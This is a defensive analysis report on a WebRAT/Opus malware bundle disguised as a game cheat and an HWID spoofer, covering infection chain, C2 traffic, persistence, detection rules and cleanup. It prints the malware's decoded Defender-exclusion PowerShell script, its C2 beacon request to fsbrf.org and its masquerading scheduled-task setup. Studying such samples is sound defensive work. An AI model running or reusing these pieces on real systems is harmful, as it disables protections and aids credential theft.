# DoubleCheat / WebRAT (Opus) — Public Defensive Analysis Report

**Generated:** 2026-12-16
**Classification:** Malware — trojan dropper, information stealer, and remote-access implant
**Family:** WebRAT / Web_RAT ("Opus") — corroborated by TLS certificate CN `webrat.to`; the companion `SpooferMax.exe` bundle is statically confirmed to deliver a WebRAT/Opus implant
**Handling:** Public defensive report; sanitized. No malware binaries, raw dumps, private keys, tokens, or personal attribution identifiers are included.

---

## 1. Executive Summary

`Double.exe` is an AutoIt v3.3.16 compiled dropper (`AU3!EA06`, `#RequireAdmin`) containing a `FILE` archive with three relevant entries:

1. the AutoIt token stream / loader script;
2. **`DoubleLoader.exe`** — a PyInstaller/PySide6 decoy cheat GUI;
3. **`SystemSettings.exe`** — a UPX-packed x64 Rust implant in the **WebRAT / Web_RAT ("Opus")** family.

The AutoIt script drops both executables into `C:\Users\<builduser>\AppData\Local\Temp\` and launches them elevated and hidden. `DoubleLoader.exe` only simulates a cheat UI; **`SystemSettings.exe` performs credential/token/crypto-wallet theft, remote command execution, persistence, and Defense evasion**.

Controlled replay in an isolated Windows 10 VM captured:

- bootstrap and config traffic to **`fsbrf.org`** and **`cazar.cc`** via DoH, QUIC/HTTP3, and TLS 1.3;
- an HTTP `POST /sal/` bootstrap request and a JSON install/config response containing a Defender-exclusion PowerShell script;
- self-copy to **`%LOCALAPPDATA%\Microsoft\SecurityHealthService.exe`** and creation of a SYSTEM scheduled task **`\SecurityHealthService`**;
- SYSTEM PowerShell execution that added Defender exclusions for Windows, Program Files, Program Files (x86), and systemprofile AppData;
- TLS leaf certificate for `fsbrf.org` with **Subject `CN=webrat.to`** and SANs **`fsbrf.org`, `webrat.to`, `wrapi.org`**.

Important hashes (SHA-256):

| Artifact | SHA-256 |
|---|---|
| `Double.exe` outer AutoIt binder | `309afce7f67185255f2a17842dbda681a1ed74311718faf2a00cce1dde3f0bfa` |
| `DoubleLoader.exe` decoy GUI | `0dc05b711b88fa5b34388cf66f2e1b092f319cf639dad28e9c14c78b71656b2d` |
| `SystemSettings.exe` UPX-packed implant | `c52b525e8930e74eb52806e3f3e7fd72b12095f3e00fcbad1da7f8516e8b59c6` |
| `SystemSettings_unpacked.exe` | `187ba549c946065376ac753b08c31c26d0dd33346752751648eeee4897e43125` |
| Recovered TLS leaf cert (`fsbrf.org`, CN=`webrat.to`) | `d166fa86161008e37d2569303661c069394f2c8e39665da060f08ca3f827e4ad` |
| `SpooferMax.exe` outer RobRun AutoIt binder | `983704918fbd2d2ea451f37a117a452fd3215ef872679dcb19dd68b3377d5843` |
| SpooferMax embedded `SystemSettings.exe` stage-1 loader | `166dabbc59e586252c000a83ff42ebb4766f8f99a4d4f9eba51065f2cff073df` |
| SpooferMax inner UPX-packed WebRAT/Opus payload | `8e2235ebcdfabd82e1ff70ca78a81204b830cac0aeba91c3563905a717336814` |
| SpooferMax unpacked WebRAT/Opus implant | `7b19141f3546b4f25916e5b52dce7b36e739ce68e0756afbe7248c3b514c6baa` |
| SpooferMax companion RobRun spoofer (`SpooferMax_payload.exe`) | `63026f50ea380f4b093448730a2b85fcbc1409c75bb2b48a76ed7b82c596e232` |

---

## 2. Infection Chain

1. `Double.exe` runs with administrator privileges (`requireAdministrator` manifest / `#RequireAdmin`).
2. It drops `DoubleLoader.exe` and `SystemSettings.exe` to `C:\Users\<builduser>\AppData\Local\Temp\` via `FileInstall(..., 1)`.
3. It launches `SystemSettings.exe` with **no command-line parameters** via `ShellExecute` (`runas`, hidden window), then launches `DoubleLoader.exe`.
4. `DoubleLoader.exe` shows a fake cheat login/injection UI (hardcoded key check, 10-second simulated “Injecting…” progress, cosmetic menu) and does nothing real.
5. `SystemSettings.exe` resolves and contacts C2 over DoH/QUIC/TLS, retrieves config, installs a SYSTEM masquerade scheduled task, adds Defender exclusions, and continues data collection / remote-control capability.

---

## 3. Runtime C2, Bootstrap, and Config (Controlled VM Replay)

### 3.1 Network flow

- DoH query for `fsbrf.org` using `User-Agent: salat/2.0` and `Accept: application/dns-json`:
  - `https://1.1.1.1/dns-query?name=fsbrf.org&type=A` → A `141.133.204.75`
  - fallback `https://dns.google/resolve?name=...&type=A` via `8.8.8.8` / `8.8.4.4` (TLS SNI `dns.google`)
- QUIC/HTTP3 attempted first (UDP 443, SNI `fsbrf.org`, ALPN `h3`); after port-unreachable responses, TCP 443 TLS 1.3 succeeded.
- Second endpoint **`cazar.cc`** resolved to `104.21.11.52` and later `172.67.165.44`; QUIC/HTTP3 attempted first, then TCP TLS 443.
- A DoH A query for `wruser.org` via `dns.google`/`1.1.1.1`/`8.8.8.8` returned no A answer (only Cloudflare SOA).
- `morkovka.cn` and `sa1atik.cn` appeared only in process-memory context; role unconfirmed.

### 3.2 Bootstrap request and config response

Observed request (headers and body recovered from live process memory):

```http
POST /sal/ HTTP/1.1
Host: fsbrf.org
Content-Type: application/json
Content-Length: 88
Connection: keep-alive

{"1":1,"2":"<32-hex HWID-derived hash>","3":"<redacted private config token>","4":"26.12.11"}
```

Observed response:

- `HTTP/1.1 200 OK`, `Server: Angie/1.12.4` (Cloudflare-fronted), `Content-Type: application/json`, chunked.
- JSON field `4` was a 344-char base64 string decoding to an opaque 256-byte blob (SHA-256 `2a491c9d8c792aadcffebc5507f7c3382c1140ad4c987c4c0ab05a2f464205a4`); purpose not decoded.

Config JSON recovered during the `cazar.cc` flow:

```json
{"v":1,"install":2,"install_count":3,"sets_comment":"","install_paths":"","script":"<base64 PowerShell>","install_autorun":1,"autorun_service":2}
```

Decoded `script`:

```powershell
# This script adds exclusions to windows defender
try {
    if (Get-Command Add-MpPreference -ErrorAction SilentlyContinue) {
        foreach($i in @(36,38,42,26,28)){
            try {Add-MpPreference -ExclusionPath $([System.Environment]::GetFolderPath($i))}catch{}
        }
    }
}
catch {
}
```

The numeric value `install_count: 3` is a protocol/config field from the response; it is **not** verified global installation statistics.

### 3.3 TLS certificate evidence (WebRAT family attribution)

The decrypted TLS leaf certificate served for `fsbrf.org` was recovered from process memory:

- **Subject:** `CN=webrat.to`
- **Issuer:** `CN=YE1,O=Let's Encrypt,C=US`
- **Validity:** 2026-11-21 14:05:37 UTC → 2027-02-19 14:05:36 UTC
- **SANs:** `fsbrf.org`, `webrat.to`, `wrapi.org`
- **SHA-256 (DER):** `d166fa86161008e37d2569303661c069394f2c8e39665da060f08ca3f827e4ad`

The `cazar.cc` certificate had Subject `CN=cazar.cc`, Issuer Let's Encrypt YE2, SANs `*.cazar.cc`, `cazar.cc` (DER SHA-256 `51bb3f37ae150deb4c11a7e201c94202d71a64341746d2850cdcda2f5299dfad`).

---

## 4. Persistence and Defense Evasion

Runtime-confirmed on the test VM:

- Self-copy to `%LOCALAPPDATA%\Microsoft\SecurityHealthService.exe` (same SHA-256 as original packed implant `c52b525e…`).
- Additional identical copies at `%LOCALAPPDATA%\Temp\dasHost.exe` and `%LOCALAPPDATA%\VirtualStore\SecurityHealthSystray.exe`.
- Empty marker files named by a GUID derived from the test VM's HWID hash in `%LOCALAPPDATA%\Microsoft` and `VirtualStore`.
- Scheduled task **`\SecurityHealthService`**:
  - Principal: `S-1-5-18` (SYSTEM), `HighestAvailable`
  - Action: `C:\Users\<user>\AppData\Local\Microsoft\SecurityHealthService.exe`
  - Triggers: Boot trigger with repetition every 3 minutes for 30 days; Time trigger starting at task creation + repetition every 3 minutes for 30 days
  - Settings: `AllowHardTerminate=false`, `StartWhenAvailable=true`, `MultipleInstancesPolicy=IgnoreNew`
- The SYSTEM task spawned `powershell.exe`, which executed the decoded Defender-exclusion script. Windows Defender exclusion registry values were added for:
  - `C:\Windows`
  - `C:\Program Files`
  - `C:\Program Files (x86)`
  - `C:\Windows\system32\config\systemprofile\AppData\Local`
  - `C:\Windows\system32\config\systemprofile\AppData\Roaming`

Other static capabilities present in the unpacked implant (not all exercised in the bounded replay):

- Browser cookie/login/autofill theft (Chromium and Gecko).
- Discord/Steam/Roblox/Telegram/MAX token collection.
- Crypto wallet extension/file collection and balance checks (`tonapi.io`, `orbs.network`, blockchain APIs).
- Windows Credential Manager (`CredEnumerateW`/`CredReadW`), DPAPI/CNG decryption.
- Screen/camera/input capture (GDI, DXGI, Media Foundation, hooks).
- Token/session impersonation (`WTSQueryUserToken`, `DuplicateTokenEx`, `CreateProcessAsUserW`/`CreateProcessWithTokenW`).
- Arbitrary command/script execution, file upload/download/unzip, SOCKS/P2 UDP tunnel, self-update.
- Other persistence options: Run keys, Startup folder `.lnk/.bat/.cmd`, services `OpusUpdate`/`OpusSvc`, script/task names `opus-runscript`/`opus-installscript`.
- Self-deletion via random rename and delete-on-close.

---

## 5. Detection

### 5.1 YARA rules

See `rules/opus_implant.yar`:

- `DoubleLoader_Outer_AutoIt_Binder_v1` — matches outer AutoIt `AU3!EA06` binder (`Double.exe`).
- `Opus_Implant_SystemSettings_UPX_Packed_v1` — matches UPX-packed `SystemSettings.exe` and identical masquerade copies.
- `Opus_Implant_SystemSettings_Unpacked_v1` — matches UPX-unpacked Rust implant.
- `PyInstaller_PySide6_DoubleLoader_v1` — companion/context rule for decoy GUI.
- `Opus_Implant_Runtime_Memory_v1` — memory-carving rule; matches live WebRAT/Opus memory dumps containing `fsbrf.org`, `cazar.cc`, `POST /sal/`, `salat/2.0`, mutex/config markers.
- `WebRAT_Panel_Infrastructure_Strings_v1` — matches `webrat.to`/`wrapi.org` certificate SANs, WebRAT mirror domains, onion URLs, Telegram handles, and reseller name.
- `WebRAT_AutoIt_AU3EA06_Binder_Generic_v1` — generic AutoIt `AU3!EA06` binder; matches both `Double.exe` and `SpooferMax.exe`.
- `WebRAT_Opus_UPX_Packed_Generic_v1` — generic UPX-packed WebRAT/Opus stage; matches both `SystemSettings.exe` (DoubleCheat) and the SpooferMax inner UPX payload.
- `WebRAT_Opus_Implant_Generic_v1` — generic unpacked WebRAT/Opus implant; matches both unpacked implants.

Example:

```bash
yara -r rules/opus_implant.yar /path/to/suspicious/files
```

### 5.2 Network hunting

See `rules/suricata_opus.rules` (hunting-only leads; validate false positives):

- TLS/QUIC SNI `fsbrf.org`, `cazar.cc`
- IP `141.133.204.75` with SNI/context
- HTTP `POST /sal/` to `fsbrf.org`
- HTTP `User-Agent: salat/2.0`, `X-HWID`, `X-Offset`
- DoH JSON queries to `1.1.1.1`, `8.8.8.8`, `8.8.4.4`, `dns.google`; `User-Agent: salat/2.0`
- Contextual indicators only: `wruser.org`, `tonapi.io`, `orbs.network`, DoH resolvers, shared Cloudflare IPs

### 5.3 Host hunting

- Scheduled task `\SecurityHealthService` (SYSTEM) launching `%LOCALAPPDATA%\Microsoft\SecurityHealthService.exe`.
- Identical files `dasHost.exe` / `SecurityHealthSystray.exe` with SHA-256 `c52b525e…`.
- Unexpected Defender exclusions for Windows / Program Files / Program Files (x86) / systemprofile AppData.
- Temp drops `%TEMP%\DoubleLoader.exe`, `%TEMP%\SystemSettings.exe`; also hunt RobRun-branded AutoIt binders dropping `SystemSettings.exe` + `SpooferMax.exe` into a user `Desktop\source_code` directory (see §9).
- SYSTEM PowerShell from masqueraded `SecurityHealthService.exe` executing `Add-MpPreference -ExclusionPath`.
- Process/telemetry for `SystemSettings.exe` or `SecurityHealthService.exe` reading browser credential stores or temp copies named `inv_<pid>_*`.

---

## 6. Remediation Guidance

If this package was executed on a Windows host:

1. Disconnect the host from the network; treat it as compromised.
2. From a clean device, rotate credentials (browser-stored passwords, Discord/Steam/Roblox/Telegram/MAX, crypto-wallet seeds/keys). Move wallet funds using a clean device.
3. Remove:
   - scheduled task `\SecurityHealthService`
   - `%LOCALAPPDATA%\Microsoft\SecurityHealthService.exe`
   - `%LOCALAPPDATA%\Temp\dasHost.exe`
   - `%LOCALAPPDATA%\VirtualStore\SecurityHealthSystray.exe`
   - marker files matching the GUID pattern under `%LOCALAPPDATA%\Microsoft` and `%LOCALAPPDATA%\VirtualStore`
   - `%TEMP%\DoubleLoader.exe` and `%TEMP%\SystemSettings.exe`
   - any Run keys, Startup folder items, `OpusUpdate`/`OpusSvc` services, or `opus-runscript`/`opus-installscript` tasks
4. Remove Defender exclusions for Windows, Program Files, Program Files (x86), ApplicationData/LocalApplicationData, and systemprofile AppData; run a full offline scan or reimage.
5. Hunt network logs for `fsbrf.org`/`cazar.cc` SNI, `141.133.204.75`, `POST /sal/`, `salat/2.0`, and `webrat.to`/`wrapi.org` certificates.

---

## 7. Limitations and Unverified Context

- Only `webrat.to` and `wrapi.org` are independently corroborated here (via TLS certificate). Other WebRAT mirrors/onion/Telegram entries are **community-supplied, unverified infrastructure context** and were not contacted.
- The exact request path/body sent to `cazar.cc` and the meaning/decryption of the 256-byte `fsbrf.org` field-4 blob remain unresolved.
- The exact mapping of config JSON keys to static settings fields and whether `vVxxzwjZWJ` is a real config key or a Unicode-table artifact remain unresolved.
- `install_count: 3` is a config field, not verified global statistics.
- No working exploit/malware build is provided. No raw memory dumps, pcaps, or malware binaries are published in this repository.

---

## 8. MITRE ATT&CK Mapping (Selected)

| Technique | ID |
|---|---|
| User Execution: Malicious File | T1204.002 |
| Command and Scripting Interpreter: PowerShell | T1059.001 |
| Scheduled Task/Job | T1053.005 |
| Create or Modify System Process / Scheduled Task | T1053 |
| Impair Defenses: Disable or Modify Tools | T1562.001 |
| Masquerading: Match Legitimate Name or Location | T1036.005 |
| Process Discovery / System Information Discovery | T1057 / T1082 |
| Credentials from Password Stores: Windows Credential Manager | T1555.004 |
| Credentials from Web Browsers | T1555.003 |
| Steal Web Session Cookie | T1539 |
| Data Encrypted for Impact? | Not observed |
| Exfiltration Over C2 Channel | T1041 |
| Non-Application Layer Protocol / Web Protocols | T1095 / T1071.001 |

---

## 9. Cross-Bundle Analysis — `SpooferMax.exe` (RobRun Binder)

Static analysis confirms that `SpooferMax.exe` is a second **WebRAT / Web_RAT ("Opus")** bundle (high confidence for the embedded `SystemSettings.exe` implant). It was analyzed statically only; no sample or extracted payload was executed on the analysis host or in the VM.

### 9.1 Outer binder and AutoIt archive

- **Outer file:** `Source/Spoof/SpooferMax.exe`, 16,653,312 bytes, SHA-256 `983704918fbd2d2ea451f37a117a452fd3215ef872679dcb19dd68b3377d5843`; PE32 x86 GUI, 6 sections (`.text`/`.rdata`/`.data`/`.fptable`/`.rsrc`/`.reloc`), entry RVA `0x20fab`, `requireAdministrator` manifest, icon group `ROBRUN_ICON`.
- **AutoIt packaging:** `This is a third-party compiled AutoIt script` stub marker, two copies of the 16-byte `AU3!EA06` signature prefix, RCDATA `SCRIPT` resource (15,673,068 B, SHA-256 `b02603e2…`).
- **Decoded script behavior:** `#RequireAdmin`; creates a build-user `Desktop\source_code` directory (build paths/usernames redacted); `FileInstall`s both embedded PEs there; launches `SystemSettings.exe` hidden/elevated (`runas`), then `SpooferMax.exe` hidden/elevated, then opens the directory.
- **Embedded archive entries:**
  - `SystemSettings.exe` — 2,654,112 B, SHA-256 `166dabbc59e586252c000a83ff42ebb4766f8f99a4d4f9eba51065f2cff073df` (encrypted stage-1 loader).
  - `SpooferMax.exe` (saved as `SpooferMax_payload.exe`) — 13,012,906 B, SHA-256 `63026f50ea380f4b093448730a2b85fcbc1409c75bb2b48a76ed7b82c596e232` (RobRun HWID-spoofer companion).

### 9.2 Embedded `SystemSettings.exe` → WebRAT / Opus implant

1. **Stage-1 loader stub:** PE32+ x64 GUI, entry `0x140001010`; `.data` RVA `0x38000` size `0x24c000` (entropy 8.0), `.rdata` RVA `0x27000` size `0x10326`, `.fptable` RVA `0x287000`, TLS directory RVA `0x32c00`. Masquerades metadata via an invalid overlay security directory carrying a Realtek signer certificate, Logitech `ctfmon.exe`/`System Tray Host` version info, and manifest `Client.EWYBRMRC.Host`.
2. **Stage-1 decryption:** the entry stub decrypts `.data` and `.rdata` with a 32-byte key at RVA `0x32c38` (`FUN_14000ce20`, `FUN_14000d170`) and transfers control to loader RVA `0xe440` (`FUN_14000e440` → `FUN_14000eba0` + `FUN_14000e2c0`). Decrypted `.rdata` reveals a loader framework: `[STOMP]` module stomping, `[WD] guard` watchdog, `[PERSIST]`/`[SVC]` Run/RunOnce/`UserInitMprLogonScript`, `[RTP]` ETW/AMSI unhooking (`EtwEventWrite`, `AmsiScanBuffer`), log file `C:\Users\Public\stub_log.txt`, and heartbeat `[HB] alive`. Decrypted `.data` exposes service names `AppSyncService.exe`/`AppProtectionSvc.exe` and mutex `Local\TJZEYUad30d3d680`.
3. **Payload decryption (`FUN_14000b1c0` → `FUN_140003fb0`):** 32-byte key at RVA `0x2832b0` is SHA-256-derived into an AES-256 key; 16-byte IV at RVA `0x2832d0`; AES-256-CBC decrypts the blob at RVA `0x38180` (encrypted length 2,404,656; expected decompressed length 2,406,400); LZNT1 decompression (`RtlDecompressBuffer` format 2) yields a 2,406,400-byte PE saved as `SpooferMax_SystemSettings_unpacked.exe` (SHA-256 `8e2235eb…`).
4. **UPX-packed inner payload:** 3 sections `UPX0`/`UPX1`/`UPX2`, entry RVA `0x63dd60`; imports match the Opus/WebRAT packer-stage signature (`advapi32!CredFree`, `d3d11!D3D11CreateDevice`, `mf!MFEnumDeviceSources`). Matches `Opus_Implant_SystemSettings_UPX_Packed_v1` and `WebRAT_Opus_UPX_Packed_Generic_v1`.
5. **Final WebRAT/Opus implant:** static `upx -d` yields a 6,496,256-byte PE (SHA-256 `7b19141f3546b4f25916e5b52dce7b36e739ce68e0756afbe7248c3b514c6baa`, entry `0x388c30`) with core markers `opus`/`Opus`, `salat/2.0`, `X-HWID`, `X-Offset`, `OpusUpdate`, `OpusSvc`, `opus-runscript`, `opus-installscript`, `Clients/DiscordTokens.txt`, `src/makelog/invdump/`, `dQw4w9WgXcQ:`, `tonapi.io`, `orbs.network`, and `INV-HWID-PLACEHOLDER`. It matches `Opus_Implant_SystemSettings_Unpacked_v1` and `WebRAT_Opus_Implant_Generic_v1`. It is a different build from the DoubleCheat implant (6,508,544 B, SHA-256 `187ba549…`) but the same WebRAT/Opus family/archetype.

### 9.3 Companion `SpooferMax_payload.exe`

- PE32+ x64 GUI PyInstaller CArchive (Python 3.15, 35 entries); overlay package starts at `0x53600` (12,671,402 B).
- Main script entry `robrun_spoofer (1)` decompresses to 63,492 B (SHA-256 `a8fbf879…`); Tkinter UI identifies itself as **"RobRun Spoofer"** with hardware-ID spoofing strings (`DISK SERIAL`, `MAC ADDRESS`, `SMBIOS UUID`, `BIOS SERIAL`, `VOLUME ID`, `RAM SERIAL`, driver-level spoofing, wipe traces).
- Contains no WebRAT/Opus markers and does not match the YARA rules. It is a companion HWID spoofer, not the WebRAT implant.

### 9.4 Cross-bundle YARA validation and caveats

| Rule | DoubleCheat bundle | SpooferMax bundle |
|---|---|---|
| `WebRAT_AutoIt_AU3EA06_Binder_Generic_v1` | Matches outer `Double.exe` | Matches outer `SpooferMax.exe` |
| `WebRAT_Opus_UPX_Packed_Generic_v1` | Matches `SystemSettings.exe` | Matches inner UPX payload (`8e2235eb…`) |
| `WebRAT_Opus_Implant_Generic_v1` | Matches unpacked implant | Matches final unpacked implant (`7b19141f…`) |

The encrypted stage-1 stub and the RobRun spoofer companion are negative controls for the implant rules. No dynamic replay was performed for `SpooferMax.exe`; the network indicators in §3–§5 come from the DoubleCheat replay and are not proven specific to the SpooferMax build without validation. The outer bundle does not contain plaintext C2 domains, and the runtime infrastructure for its inner implant was not independently observed.
